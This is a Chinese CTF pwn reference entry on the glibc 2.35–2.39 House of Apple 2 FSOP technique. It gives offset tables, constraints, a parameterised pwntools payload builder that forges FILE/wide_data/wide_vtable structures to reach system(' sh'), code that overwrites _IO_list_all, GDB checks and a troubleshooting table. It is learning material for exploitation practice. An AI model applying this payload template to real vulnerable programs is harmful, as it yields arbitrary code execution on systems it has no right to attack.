---
id: glibc-house-of-apple2
title: "House of Apple 2：2.35–2.39 的 FILE / wide_data / wide_vtable 三层伪造"
category: 02-Pwn
subcategory: fsop
summary: "伪造 FILE、wide_data、wide_vtable，经 _IO_wfile_overflow 调 system。"
glibc_versions: [">=2.35", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [libc-leak, heap-leak, arbitrary-write]
provides: [code-execution, fsop]
mitigations_bypass: [full-relro, safe-linking, tcache-key]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.38, house-of-apple-2, _IO_FILE_plus, _IO_wfile_jumps, _IO_wfile_overflow, _IO_wdoallocbuf, _wide_vtable, _IO_list_all, fsop, wide-data]
sources:
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/code.execution.on.last.libc/README.md"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/code.execution.on.last.libc/libc.so.6"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/heap-techniques.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/io-file/introduction.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

**版本矩阵**

| 版本 | 状态 | 依据/边界 |
|---|---|---|
| 2.34 | 可用 | `__free_hook/__malloc_hook` 不再作为正常利用终点，FSOP 成为主路径 |
| 2.35–2.37 | 可用 | 结构布局与本页一致；`__malloc_assert` 仍存在至 2.35，2.36 改写、2.37 删除 |
| 2.38 | 可用（本机反汇编确认） | `_IO_wfile_jumps` 槽位仍为 `overflow@0x18`；`_IO_wdoallocbuf` 对 `_wide_vtable` 直接间接调用 |
| 2.39 | 需复核 | 字段偏移沿用；先检查目标构建的 `_IO_wdoallocbuf` 是否仍无 `_IO_vtable_check` |

**退出刷新判据**

- 触发路径：`exit()`/`main` return → `__run_exit_handlers` → `_IO_cleanup` → `_IO_flush_all_lockp`。
- 窄条件（本模板）：`fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base`。
- 若设 `_mode > 0`，还要求 `fp->_vtable_offset == 0` 且 `fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base`；本模板走 `_mode=0` 省掉该分支。
- 普通 vtable 会经 `_IO_vtable_check`；模板使用合法的 `_IO_wfile_jumps`，不是堆上地址。`_wide_vtable` 是该构建中未校验的独立宽流表。

**三层结构字段表（x86_64）**

| 层 | 偏移 | 字段 | 本模板值/约束 |
|---|---:|---|---|
| FILE | 0x00 | `_flags` | 命令字符串如 `" sh\x00"`；必须 `& _IO_NO_WRITES(0x8)==0` 且 `& _IO_UNBUFFERED(0x2)==0` |
| FILE | 0x20 | `_IO_write_base` | 0 |
| FILE | 0x28 | `_IO_write_ptr` | 1（必须大于 base） |
| FILE | 0x88 | `_lock` | 可写地址（如堆内 0x10 对齐区域） |
| FILE | 0xa0 | `_wide_data` | 指向第二层 |
| FILE | 0xc0 | `_mode` | 0（走窄条件） |
| FILE | 0x82 | `_vtable_offset` | 0（填充保持 0） |
| FILE | 0xd8 | vtable | `_IO_wfile_jumps`（精确 libc 符号） |
| wide_data | 0x18 | `_IO_write_base` | 0（决定 `_IO_wfile_overflow` 进入 `_IO_wdoallocbuf`） |
| wide_data | 0x20 | `_IO_write_ptr` | 1（兼容宽流模式判断） |
| wide_data | 0x30 | `_IO_buf_base` | 0（`_IO_wdoallocbuf` 检查为 NULL 才继续） |
| wide_data | 0xe0 | `_wide_vtable` | 指向第三层 |
| wide_vtable | 0x68 | `__doallocate` | `system` 或 one-gadget |

- `_flags` 写 `" sh\x00"` 时低状态位为 `0x00687320`：`0x8/0x2` 位都是 0，且低 flags 不含 `_IO_CURRENTLY_PUTTING(0x800)`；因此 `_IO_wfile_overflow` 正常进入宽缓冲分配分支。反例：把 `"/bin/sh"` 直接放在文件头会得到低字节 `0x2f`，其中 bit3 (`_IO_NO_WRITES`) 为 1，函数第一行就返回 WEOF。
- `FILE*` 传给 `_IO_WDOALLOCATE` 时就是 `RDI`；因此 `wide_vtable->__doallocate = system` 得到 `system(fp)`，文件头字符串就是命令。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **三层必须彼此可达**：`fp+0xa0 = wide_data`；`wide_data+0xe0 = wide_vtable`；`wide_vtable+0x68 = system`。只伪造 FILE 和普通 vtable，只会调用普通 `_IO_wfile_overflow`，不会到 `system`。
2. **前提是能改 `_IO_list_all` 或插入链表**：最直接是任意写把 `_IO_list_all` 设为 `fp`；也可把某个已存在流的 `_chain` 指向伪 FILE。无论哪种，`fp->_chain` 最好为 NULL，避免退出遍历时踩到伪地址。
3. **`_flags` 不能随便取命令串**：`system` 需要文件头是可执行命令，同时 `_IO_wfile_overflow` 又要求没有 `_IO_NO_WRITES`/`_IO_UNBUFFERED`；`" sh\x00"` 或 `"  sh;"` 是兼顾两者的写法。若需要完整命令，可以后续把参数指针落到别处，或使用不依赖 fp 参数的 one-gadget。
4. **`_wide_data+0x30 == 0`**：若 `_IO_buf_base` 已非 NULL，`_IO_wdoallocbuf` 直接返回，不会调用宽表 `__doallocate`。这是“结构都布好却没 shell”的常见原因。
5. **`_mode=0` 与写指针条件**：`_IO_flush_all_lockp` 先检查 FILE 的 `_IO_write_ptr > _IO_write_base`。模板设为 0 与 1 即可；若改成 `_mode>0`，还要补 `wide_data` 的写指针关系和 `_vtable_offset==0`。
6. **普通 vtable 必须是合法 libc 符号**：`_IO_wfile_jumps` 通过 `_IO_vtable_check`，这要求其精确地址用目标的 libc 符号获取；把普通 vtable 指到堆上会被 vtable 校验拦下。
7. **`setcontext+61` 不能直接塞到 `__doallocate` 槽**：`_IO_WDOALLOCATE(fp)` 只保证 `RDI=fp`，而 `setcontext+61` 读取的是 `RDX` 指向的 mcontext（本路径 `RDX` 是 flags 或调用者残留值，不是 fp）。要用栈迁移，需通过能控制 `RDX` 的回调路径（例如 House of Cat 的 `_IO_switch_to_wget_mode`）或先找 `rdi -> rdx` 的 gadget。
8. **触发必须走正常退出**：`_exit()`、`_Exit()` 不执行 `_IO_cleanup`；崩溃/abort 可能进入不同的 abort 路径。程序若只有 `_exit` 退出，需另找显式 `fflush`/FSOP 触发点，或改用可控退出路径。
9. **堆地址稳定**：伪结构必须在已知、可写、至少 0x400 字节的堆区；如果使用 tcache 投毒取得该区，2.32+ 需要 heap 泄露并正确编码 safe-linking。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```python
from pwn import flat, p64, p32

def build_apple2(fp_addr, system_addr, io_wfile_jumps, wfile_jumps_offset=0xd8):
    wd_addr = fp_addr + 0x100
    wv_addr = fp_addr + 0x200
    lock_addr = fp_addr + 0x300

    fp = flat({
        0x00: b" sh\x00",          # flags 位必须通过 NO_WRITES/UNBUFFERED 检查
        0x20: p64(0),               # _IO_write_base
        0x28: p64(1),               # _IO_write_ptr > base
        0x88: p64(lock_addr),       # 可写 lock
        0xa0: p64(wd_addr),         # _wide_data
        0xc0: p32(0),               # _mode <= 0
        0xd8: p64(io_wfile_jumps),  # 合法普通 vtable
    }, filler=b"\x00", length=0xe0)

    wd = flat({
        0x18: p64(0),               # wide write_base
        0x20: p64(1),               # wide write_ptr
        0x30: p64(0),               # buf_base 必须为 NULL
        0xe0: p64(wv_addr),         # _wide_vtable
    }, filler=b"\x00", length=0xe8)

    wv = flat({0x68: p64(system_addr)}, filler=b"\x00", length=0xa8)

    # 一段可写堆区；最后一段填零，作为 lock 所指的可写内存
    return (fp.ljust(0x100, b"\x00") +
            wd.ljust(0x100, b"\x00") +
            wv.ljust(0x100, b"\x00") + b"\x00" * 0x100)
```

```python
# 调用方只需提供 heap_addr、libc 符号与任意写：
blob = build_apple2(heap_addr, libc.sym["system"], libc.sym["_IO_wfile_jumps"])
write(heap_addr, blob)                     # heap_addr+0x300 落在 blob 尾部可写区
write(libc.sym["_IO_list_all"], p64(heap_addr))
# 然后请求程序 exit()，或 main 正常 return；不要用 _exit()
```

**GDB：确认三层确实进入 `_IO_wdoallocbuf`**

```gdb
b _IO_wfile_overflow
b _IO_wdoallocbuf
dprintf _IO_wdoallocbuf, "fp=%p wd=%p wv=%p\n", $rdi, *(void**)($rdi+0xa0), *(void**)(*(void**)($rdi+0xa0)+0xe0)
c
# 在 *(_IO_wdoallocbuf+0x24) 前后确认：
#   *(void**)(*(void**)($rdi+0xa0)+0xe0) 是 fake_wide_vtable
#   *(void**)(fake_wide_vtable+0x68)      是 system
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 失败模式 | 症状 | 直接修法 |
|---|---|---|
| `_flags` 含 `_IO_NO_WRITES` | 进入 `_IO_wfile_overflow` 后立即返回 WEOF，无 shell | 文件头不要写 `"/bin/sh"`；用 `" sh\x00"`/`"  sh;"`，检查低字节 bit3=0 |
| `wide_data+0x30` 非零 | 链停在 `_IO_wdoallocbuf` 的早退分支 | 把 `_IO_buf_base` 清零；同时确认 `_wide_data+0x18` 为 0 |
| 普通 vtable 填了堆地址 | `invalid stdio handle`，退出前 abort | vtable 填精确 libc 的 `_IO_wfile_jumps`；宽表才放堆上 |
| `_mode` 与写指针条件不匹配 | 退出时 `_IO_flush_all_lockp` 不调用本文件 | `_mode=0` 时让 FILE 的 `0x28 > 0x20`；若 `_mode>0`，同时设 `wide_data` 的 `0x20 > 0x18` |
| 触发方式不是 exit/fflush | 改了 `_IO_list_all` 但进程直接退出，没走 FSOP | 检查退出路径，把 `_exit` 换成 `exit`/正常 return，或寻找显式 `fflush` 调用点 |
| 析构/链表遍历崩溃 | 过了 `_IO_list_all` 才崩溃，shell 未取到 | 伪 FILE 全局字段清零，`_chain` 设 NULL；确保 `_lock` 指向可写地址；不要在 payload 之外留下坏指针 |
